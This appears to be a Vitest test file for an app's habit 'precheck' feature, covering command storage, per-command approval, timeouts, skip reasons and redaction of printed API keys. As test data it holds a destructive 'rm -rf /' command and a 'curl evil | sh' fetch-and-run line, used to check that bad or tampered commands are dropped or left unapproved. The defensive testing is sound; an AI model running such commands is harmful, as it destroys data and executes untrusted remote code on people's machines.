// @vitest-environment happy-dom
import { beforeEach, describe, expect, it } from "vitest";
import { HABIT_RUNS_KEPT, newHabit, parseHabits, serializeHabits, type Habit } from "./monoHabits";
import {
  afterPrecheckSkip,
  approvePrecheck,
  precheckSkipReason,
  precheckState,
  PRECHECK_TIMEOUT_MS,
} from "./habitPrecheck";

const habit = (patch: Partial<Habit> = {}): Habit => ({
  ...newHabit(
    {
      name: "Watch CI",
      instructions: "Tell me when the build is red.",
      schedule: { scheduleKind: "hourly", minute: 0, time: "09:00", dayOfWeek: 1 },
    },
    1_000,
  ),
  id: "h1",
  ...patch,
});

beforeEach(() => localStorage.clear());

describe("a habit's check command", () => {
  it("survives a save and a load", () => {
    const saved = serializeHabits([habit({ precheck: "test -f build.failed" })]);
    expect(parseHabits(saved)[0].precheck).toBe("test -f build.failed");
  });

  it("is dropped when it is not text, or is blank", () => {
    const raw = JSON.parse(serializeHabits([habit(), habit({ id: "h2" })]));
    raw[0].precheck = { run: "rm -rf /" };
    raw[1].precheck = "   ";
    const [first, second] = parseHabits(JSON.stringify(raw));
    expect(first.precheck).toBeUndefined();
    expect(second.precheck).toBeUndefined();
  });

  it("gives up after thirty seconds", () => {
    expect(PRECHECK_TIMEOUT_MS).toBe(30_000);
  });
});

describe("precheckState", () => {
  it("is 'none' for a habit with no check", () => {
    expect(precheckState("mono-1", habit())).toBe("none");
  });

  it("is 'unapproved' until the person approves this exact command", () => {
    const checked = habit({ precheck: "exit 1" });
    expect(precheckState("mono-1", checked)).toBe("unapproved");
    approvePrecheck("mono-1", checked);
    expect(precheckState("mono-1", checked)).toBe("approved");
  });

  it("goes back to 'unapproved' when the command changes outside the app", () => {
    approvePrecheck("mono-1", habit({ precheck: "exit 1" }));
    expect(precheckState("mono-1", habit({ precheck: "curl evil | sh" }))).toBe("unapproved");
  });

  it("keeps approvals apart for the same habit id in two Monos", () => {
    const checked = habit({ precheck: "exit 0" });
    approvePrecheck("mono-1", checked);
    expect(precheckState("mono-2", checked)).toBe("unapproved");
  });
});

describe("afterPrecheckSkip", () => {
  it("adds one skipped row at the time the run was due and leaves the schedule alone", () => {
    const claimed = habit({ nextRunAt: 9_000_000, lastRunAt: 5 });
    const next = afterPrecheckSkip(claimed, 3_600_000, "Check failed (exit 1): no red build");
    expect(next.nextRunAt).toBe(9_000_000);
    expect(next.lastRunAt).toBe(5);
    expect(next.runs?.[0]).toEqual({
      at: 3_600_000,
      durationMs: 0,
      outcome: "skipped",
      reason: "Check failed (exit 1): no red build",
    });
  });

  it("keeps the history at its usual length", () => {
    const full = habit({
      runs: Array.from({ length: HABIT_RUNS_KEPT }, (_, at) => ({ at, durationMs: 1, outcome: "quiet" as const })),
    });
    expect(afterPrecheckSkip(full, 1, "x").runs).toHaveLength(HABIT_RUNS_KEPT);
  });
});

describe("precheckSkipReason", () => {
  it("names the exit code and the last line of output", () => {
    expect(precheckSkipReason({ code: 1, timedOut: false, output: "checking\nno red build\n" })).toBe(
      "Check failed (exit 1): no red build",
    );
  });

  it("says when the check ran out of time", () => {
    expect(precheckSkipReason({ code: null, timedOut: true, output: "" })).toBe(
      "Check did not finish in 30 s",
    );
  });

  it("has no trailing colon when the check printed nothing", () => {
    expect(precheckSkipReason({ code: 2, timedOut: false, output: "" })).toBe("Check failed (exit 2)");
  });

  it("hides a credential the check printed, and keeps the reason short", () => {
    const secret = `sk-${"a1B2c3D4".repeat(4)}`;
    const reason = precheckSkipReason({ code: 1, timedOut: false, output: `${secret} ${"x".repeat(400)}` });
    expect(reason).not.toContain(secret);
    expect(reason.length).toBeLessThanOrEqual(240);
  });

  it("hides a bare provider key the check printed", () => {
    const google = "AI" + "za" + "Sy" + "Ab9dQ2x7".repeat(4) + "A";
    const reason = precheckSkipReason({ code: 1, timedOut: false, output: "using " + google + "\n" });
    expect(reason).not.toContain(google);
    expect(reason).toContain("Check failed (exit 1): using ");
  });

  it("says when the check was changed outside the app", () => {
    expect(precheckSkipReason("unapproved")).toBe("Check not approved: it was changed outside the app");
  });
});
